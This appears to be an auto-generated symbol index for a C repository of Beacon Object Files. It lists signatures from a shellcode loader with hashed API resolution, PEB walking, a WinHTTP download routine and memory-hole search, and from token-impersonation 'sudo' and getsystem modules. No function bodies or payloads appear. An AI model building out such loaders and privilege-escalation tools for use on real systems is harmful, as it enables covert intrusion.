- `__imp_MultiByteToWideChar` (line 66) `extern PVOID __imp_MultiByteToWideChar;`
- `__imp_WideCharToMultiByte` (line 67) `extern PVOID __imp_WideCharToMultiByte;`
- `__imp_LocalAlloc` (line 68) `extern PVOID __imp_LocalAlloc;`
- `__imp_LocalFree` (line 69) `extern PVOID __imp_LocalFree;`
- `__imp_RtlZeroMemory` (line 70) `extern PVOID __imp_RtlZeroMemory;`
- `__imp_RtlCopyMemory` (line 71) `extern PVOID __imp_RtlCopyMemory;`
- `__imp_GetCurrentProcess` (line 72) `extern PVOID __imp_GetCurrentProcess;`

#### `shellcodeloader.c`
**Path:** `shellcodeloader.c`

**Functions:**
- `my_memcpy` (line 123) `static void* my_memcpy(void* dst, const void* src, size_t len)` - *================================ FUNCIONES AUXILIARES ================================*
- `my_strlen` (line 130) `static int my_strlen(const char* str)`
- `my_atoi` (line 136) `static int my_atoi(const char* str)`
- `ParseArgs` (line 145) `static void ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...`
- `HashStringFowlerNollVoVariant1aA` (line 185) `ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String)` - *================================ HASHING FNV-1a ================================*
- `HashStringFowlerNollVoVariant1aW` (line 194) `ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String)`
- `_GetModuleHandle` (line 206) `HMODULE _GetModuleHandle(ULONG dllHash)` - *================================ RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES ================================*
- `_GetProcAddress` (line 223) `FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash)`
- `GetData` (line 269) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...`
- `findMemoryHole` (line 392) `UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)` - *================================ BÚSQUEDA DE MEMORY HOLE ================================*
- `go` (line 419) `void go(char *args, int alen)` - *================================ FUNCIÓN PRINCIPAL ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 33) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 48) `#define NT_SUCCESS(Status)`
- `InitializeObjectAttributes` (line 71) `#define InitializeObjectAttributes(p, n, a, r, s)`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 261) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 262) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 263) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 264) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 265) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 266) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 267) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_CLIENT_ID` (line 51)
- `_UNICODE_STRING` (line 56)
- `_OBJECT_ATTRIBUTES` (line 62)
- `_PEB_LDR_DATA` (line 83) - *================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================*
- `_LDR_MODULE` (line 89)
- `_PEB` (line 105)
- `DATA` (line 255) - *================================ DESCARGA (reutilizada de tu loader) ================================*

**Type_Aliases:**
- `NTSTATUS` (line 46) `typedef LONG NTSTATUS;` - *================================ TIPOS NECESARIOS ================================*
- `UniqueProcess` (line 50) `typedef struct _CLIENT_ID { PVOID UniqueProcess;` - *ifndef NT_SUCCESS define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0) endif*
- `Length` (line 55) `typedef struct _UNICODE_STRING { USHORT Length;`
- `Length` (line 61) `typedef struct _OBJECT_ATTRIBUTES { ULONG Length;`
- `Reserved1` (line 83) `typedef struct _PEB_LDR_DATA { BYTE Reserved1[8];` - *================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================*
- `InLoadOrderModuleList` (line 88) `typedef struct _LDR_MODULE { LIST_ENTRY InLoadOrderModuleList;`
- `Reserved1` (line 104) `typedef struct _PEB { BYTE Reserved1[2];`
- `HINTERNET` (line 259) `typedef void* HINTERNET;`

**Variables:**
- `__imp_LoadLibraryA` (line 40) `extern PVOID __imp_LoadLibraryA;` - *================================ IMPORTS DIRECTOS ================================*
- `__imp_GetProcAddress` (line 41) `extern PVOID __imp_GetProcAddress;`

#### `sudo.c`
**Path:** `sudo.c`

**Functions:**
- `my_stricmp` (line 46) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 59) `void go(char *args, int alen)`
- `my_stricmp` (line 278) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 291) `void go(char *args, int alen)`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `TH32CS_SNAPPROCESS` (line 31) `#define TH32CS_SNAPPROCESS`
- `TH32CS_SNAPPROCESS` (line 263) `#define TH32CS_SNAPPROCESS`

**Structs:**
- `tagPROCESSENTRY32` (line 33)
- `tagPROCESSENTRY32` (line 265)

**Type_Aliases:**
- `dwSize` (line 32) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*
- `dwSize` (line 264) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*

**Variables:**
- `__imp_LoadLibraryA` (line 25) `extern PVOID __imp_LoadLibraryA;` - *Símbolos garantizados en g_symbol_table*
- `__imp_GetProcAddress` (line 26) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 27) `extern PVOID __imp_CloseHandle;`
- `__imp_ImpersonateLoggedOnUser` (line 28) `extern PVOID __imp_ImpersonateLoggedOnUser;`
- `__imp_RevertToSelf` (line 29) `extern PVOID __imp_RevertToSelf;`
- `__imp_LoadLibraryA` (line 257) `extern PVOID __imp_LoadLibraryA;` - *Símbolos garantizados en g_symbol_table*
- `__imp_GetProcAddress` (line 258) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 259) `extern PVOID __imp_CloseHandle;`
- `__imp_ImpersonateLoggedOnUser` (line 260) `extern PVOID __imp_ImpersonateLoggedOnUser;`
- `__imp_RevertToSelf` (line 261) `extern PVOID __imp_RevertToSelf;`

### H (1 files)

#### `beacon.h`
**Path:** `beacon.h`

**Imported by:** `getsystem.c`, `loader.c`, `loader_fluc.c`, `shellcodeloader.c`, `sudo.c`

**Macros:**
- `BEACON_H` (line 2) `#define BEACON_H`
- `CALLBACK_OUTPUT` (line 22) `#define CALLBACK_OUTPUT`
- `CALLBACK_ERROR` (line 23) `#define CALLBACK_ERROR`

**Structs:**
- `datap` (line 6)

### SH (1 files)

#### `build.sh`
**Path:** `build.sh`

*No symbols extracted*
